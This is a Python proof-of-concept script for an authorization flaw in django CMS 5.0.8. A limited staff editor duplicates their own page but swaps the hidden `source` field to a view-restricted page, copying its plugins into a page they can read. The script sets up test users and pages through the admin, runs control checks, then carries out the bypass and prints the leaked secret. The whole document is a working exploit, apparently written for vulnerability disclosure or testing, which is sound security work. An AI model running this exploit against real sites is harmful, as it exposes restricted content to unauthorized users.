"""PoC: django CMS 5.0.8 - a staff user who may only add pages below their own area can copy the
plugins of ANY page (including view-restricted pages they cannot see) into a new page via the
PageContent admin "duplicate" (and "add" with a page type) endpoint, by choosing the `source` field.
The source page's view/change permission is never checked.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, secrets, urllib.request, urllib.parse, urllib.error, http.cookiejar
from html.parser import HTMLParser

BASE = (sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8000').rstrip('/')
ADMIN_USER, ADMIN_PW = 'siteadmin', 'Local-test-only-0001!'   # used ONLY to create test users/pages
TAG = secrets.token_hex(4)
PW = 'Proof-' + secrets.token_hex(8) + '!'
SECRET = 'TOPSECRET-' + secrets.token_hex(8)


def fail(msg):
    print('FAIL:', msg)
    sys.exit(1)


class FormParser(HTMLParser):
    """Collects default values of the first form that has a given field."""
    def __init__(self):
        super().__init__(); self.forms = []; self.cur = None; self.sel = None; self.ta = None
    def handle_starttag(self, tag, a):
        a = dict(a)
        if tag == 'form':
            self.cur = []; self.forms.append(self.cur)
        if self.cur is None:
            return
        n = a.get('name')
        if tag == 'input' and n:
            t = (a.get('type') or 'text').lower()
            if t in ('submit', 'button', 'image', 'file'):
                return
            if t in ('checkbox', 'radio'):
                if 'checked' in a:
                    self.cur.append((n, a.get('value') or 'on'))
            else:
                self.cur.append((n, a.get('value') or ''))
        elif tag == 'select' and n:
            self.sel = n
        elif tag == 'option' and self.sel and 'selected' in a:
            self.cur.append((self.sel, a.get('value', '')))
        elif tag == 'textarea' and n:
            self.ta = n; self.cur.append((n, ''))
    def handle_endtag(self, tag):
        if tag == 'select': self.sel = None
        if tag == 'textarea': self.ta = None
    def handle_data(self, d):
        if self.ta and self.cur and self.cur[-1][0] == self.ta:
            self.cur[-1] = (self.ta, self.cur[-1][1] + d)


def form_fields(html, must_have):
    p = FormParser(); p.feed(html)
    for f in p.forms:
        if any(k == must_have for k, _ in f):
            return [(k, v) for k, v in f if '__prefix__' not in k]
    fail('form with field %r not found' % must_have)


class Session:
    def __init__(self, user=None, pw=None):
        self.cj = http.cookiejar.CookieJar()
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj), NoRedirect)
        if user:
            self.login(user, pw)

    def csrf(self):
        return next((c.value for c in self.cj if c.name == 'csrftoken'), '')

    def req(self, path, data=None):
        h = {'Referer': BASE + '/en/admin/'}
        if data is not None:
            data = urllib.parse.urlencode(data, doseq=True).encode()
            h['X-CSRFToken'] = self.csrf()
            h['Content-Type'] = 'application/x-www-form-urlencoded'
        r = urllib.request.Request(BASE + path, data=data, headers=h)
        try:
            resp = self.op.open(r, timeout=60)
            return resp.status, resp.read().decode('utf8', 'replace'), resp.headers
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf8', 'replace'), e.headers

    def login(self, user, pw):
        st, b, _ = self.req('/en/admin/login/')
        m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', b)
        if not m: fail('no login form (%s)' % st)
        st, b, h = self.req('/en/admin/login/?next=/en/admin/', {
            'csrfmiddlewaretoken': m.group(1), 'username': user, 'password': pw, 'next': '/en/admin/'})
        if st != 302: fail('login failed for %s (%s)' % (user, st))


# ------------------------------------------------------------------ setup (as siteadmin)
def create_user(adm, name, perm_suffixes):
    st, b, h = adm.req('/en/admin/auth/user/add/', {'username': name, 'usable_password': 'true',
                                                    'password1': PW, 'password2': PW, '_continue': '1'})
    loc = h.get('Location') or ''
    m = re.search(r'/user/(\d+)/change/', loc)
    if st != 302 or not m: fail('could not create user %s (%s)' % (name, st))
    uid = m.group(1)
    st, b, _ = adm.req('/en/admin/auth/user/%s/change/' % uid)
    fields = [(k, v) for k, v in form_fields(b, 'username') if k not in ('is_staff', 'user_permissions')]
    sel = re.search(r'<select name="user_permissions".*?</select>', b, re.S).group(0)
    perm_ids = [v for v, t in re.findall(r'<option value="(\d+)"[^>]*>([^<]*)<', sel)
                if any(t.endswith(s) for s in perm_suffixes)]
    if len(perm_ids) < len(perm_suffixes): fail('could not find permissions for %s' % name)
    fields += [('is_staff', 'on')] + [('user_permissions', p) for p in perm_ids] + [('_save', '1')]
    st, b, _ = adm.req('/en/admin/auth/user/%s/change/' % uid, fields)
    if st != 302: fail('could not update user %s (%s)' % (name, st))
    return int(uid)


def create_page(adm, title, slug):
    adm.req('/en/admin/cms/pagecontent/add/?language=en')
    st, b, _ = adm.req('/en/admin/cms/pagecontent/add/?language=en',
                       {'title': title, 'slug': slug, '_save': '1'})
    if st != 302: fail('could not create page %s (%s)' % (title, st))
    st, b, _ = adm.req('/en/%s/' % slug)
    pid = re.search(r'/en/admin/cms/page/(\d+)/advanced-settings/', b)
    obj = re.search(r'/en/admin/cms/placeholder/object/(\d+)/structure/(\d+)/', b)
    if st != 200 or not pid or not obj: fail('could not locate page %s (%s)' % (slug, st))
    return int(pid.group(1)), int(obj.group(1)), int(obj.group(2))


def add_note(adm, ct, pc_id, slug, body):
    st, b, _ = adm.req('/en/admin/cms/placeholder/object/%d/structure/%d/' % (ct, pc_id))
    m = re.search(r'cms-placeholder-(\d+)', b)
    if not m: fail('no placeholder found')
    q = urllib.parse.urlencode({'placeholder_id': m.group(1), 'plugin_type': 'NotePlugin',
                                'plugin_language': 'en', 'plugin_position': '1', 'cms_path': '/en/%s/' % slug})
    st, b, _ = adm.req('/en/admin/cms/placeholder/add-plugin/?' + q, {'body': body, '_save': '1'})
    if st != 200: fail('could not add plugin (%s)' % st)


def add_page_permission(adm, page_id, user_id, view_only):
    url = '/en/admin/cms/page/%d/advanced-settings/?language=en' % page_id
    st, b, _ = adm.req(url)
    if st != 200: fail('advanced settings not reachable (%s)' % st)
    fields = dict()
    lst = form_fields(b, 'pagepermission_set-TOTAL_FORMS')
    if view_only:   # "view restriction" inline: prefix pagepermission_set
        pre, extra = 'pagepermission_set', {'can_view': 'True'}
    else:           # page permission inline: prefix pagepermission_set-2
        pre, extra = 'pagepermission_set-2', {'can_add': 'on', 'can_change': 'on', 'can_delete': 'on',
                                              'can_publish': 'on', 'can_move_page': 'on'}
    total = int(dict(lst)[pre + '-TOTAL_FORMS'])
    lst = [(k, v) for k, v in lst if k != pre + '-TOTAL_FORMS']
    row = '%s-%d-' % (pre, total)
    lst += [(pre + '-TOTAL_FORMS', str(total + 1)), (row + 'id', ''), (row + 'page', str(page_id)),
            (row + 'user', str(user_id)), (row + 'group', ''), (row + 'grant_on', '5')]
    lst += [(row + k, v) for k, v in extra.items()] + [('_save', '1')]
    st, b, _ = adm.req(url, lst)
    if st != 302:
        errs = re.findall(r'class="errorlist[^"]*">(.*?)</ul>', b, re.S)
        fail('could not save page permission (%s) %s' % (st, errs[:3]))


def main():
    adm = Session(ADMIN_USER, ADMIN_PW)
    perms_editor = ['| page | Can add page', '| page | Can change page', '| plugin | Can add plugin',
                    '| plugin | Can change plugin', '| note | Can add note', '| note | Can change note',
                    '| placeholder | Can use Structure mode']
    editor_name, owner_name = 'pe_editor_' + TAG, 'pe_owner_' + TAG
    editor_id = create_user(adm, editor_name, perms_editor)
    owner_id = create_user(adm, owner_name, perms_editor)

    area_slug, secret_slug = 'pe-area-' + TAG, 'pe-secret-' + TAG
    area_pid, ct, area_pc = create_page(adm, 'PE area ' + TAG, area_slug)
    secret_pid, _, secret_pc = create_page(adm, 'PE secret ' + TAG, secret_slug)
    add_note(adm, ct, secret_pc, secret_slug, SECRET)
    # editor may add/change pages only at and below the area page
    add_page_permission(adm, area_pid, editor_id, view_only=False)
    # the secret page is view-restricted to its owner only
    add_page_permission(adm, secret_pid, owner_id, view_only=True)
    add_page_permission(adm, secret_pid, owner_id, view_only=False)
    st, b, _ = adm.req('/en/%s/' % secret_slug)
    if SECRET not in b: fail('setup: secret not rendered for admin (%s)' % st)
    print('setup: editor=%s area page=%d, secret page=%d (view-restricted to %s)' %
          (editor_name, area_pid, secret_pid, owner_name))

    # ------------------------------------------------------------------ control
    ed = Session(editor_name, PW)
    leaked = False
    for path in ['/en/%s/' % secret_slug,
                 '/en/admin/cms/placeholder/object/%d/preview/%d/' % (ct, secret_pc),
                 '/en/admin/cms/placeholder/object/%d/structure/%d/' % (ct, secret_pc),
                 '/en/admin/cms/pagecontent/%d/change/' % secret_pc]:
        st, b, _ = ed.req(path)
        print('control: editor GET %s -> %s, secret visible: %s' % (path, st, SECRET in b))
        leaked |= SECRET in b
    if leaked: fail('control failed: editor can already read the secret page')
    st, b, _ = ed.req('/en/%s/' % area_slug)
    if st != 200: fail('control: editor cannot view own area (%s)' % st)

    # ------------------------------------------------------------------ gap
    # Duplicate the editor's OWN page, but swap the hidden `source` field to the secret page.
    copy_slug = 'leak-' + TAG
    url = '/en/admin/cms/pagecontent/%d/duplicate/?language=en&parent_page=%d' % (area_pc, area_pid)
    ed.req(url)
    st, b, h = ed.req(url, {'source': str(secret_pid), 'title': 'Leak ' + TAG, 'slug': copy_slug,
                            'parent_page': str(area_pid), '_save': '1'})
    print('gap: editor POST duplicate with source=%d -> %s' % (secret_pid, st))
    st, b, _ = ed.req('/en/%s/%s/' % (area_slug, copy_slug))
    shown = SECRET in b
    print('gap: editor GET /en/%s/%s/ -> %s, secret visible: %s' % (area_slug, copy_slug, st, shown))
    if not shown:
        fail('gap not shown')
    print('leaked text:', re.search(r'TOPSECRET-[0-9a-f]+', b).group(0))
    print('PROOF: OK')
    sys.exit(0)


if __name__ == '__main__':
    main()
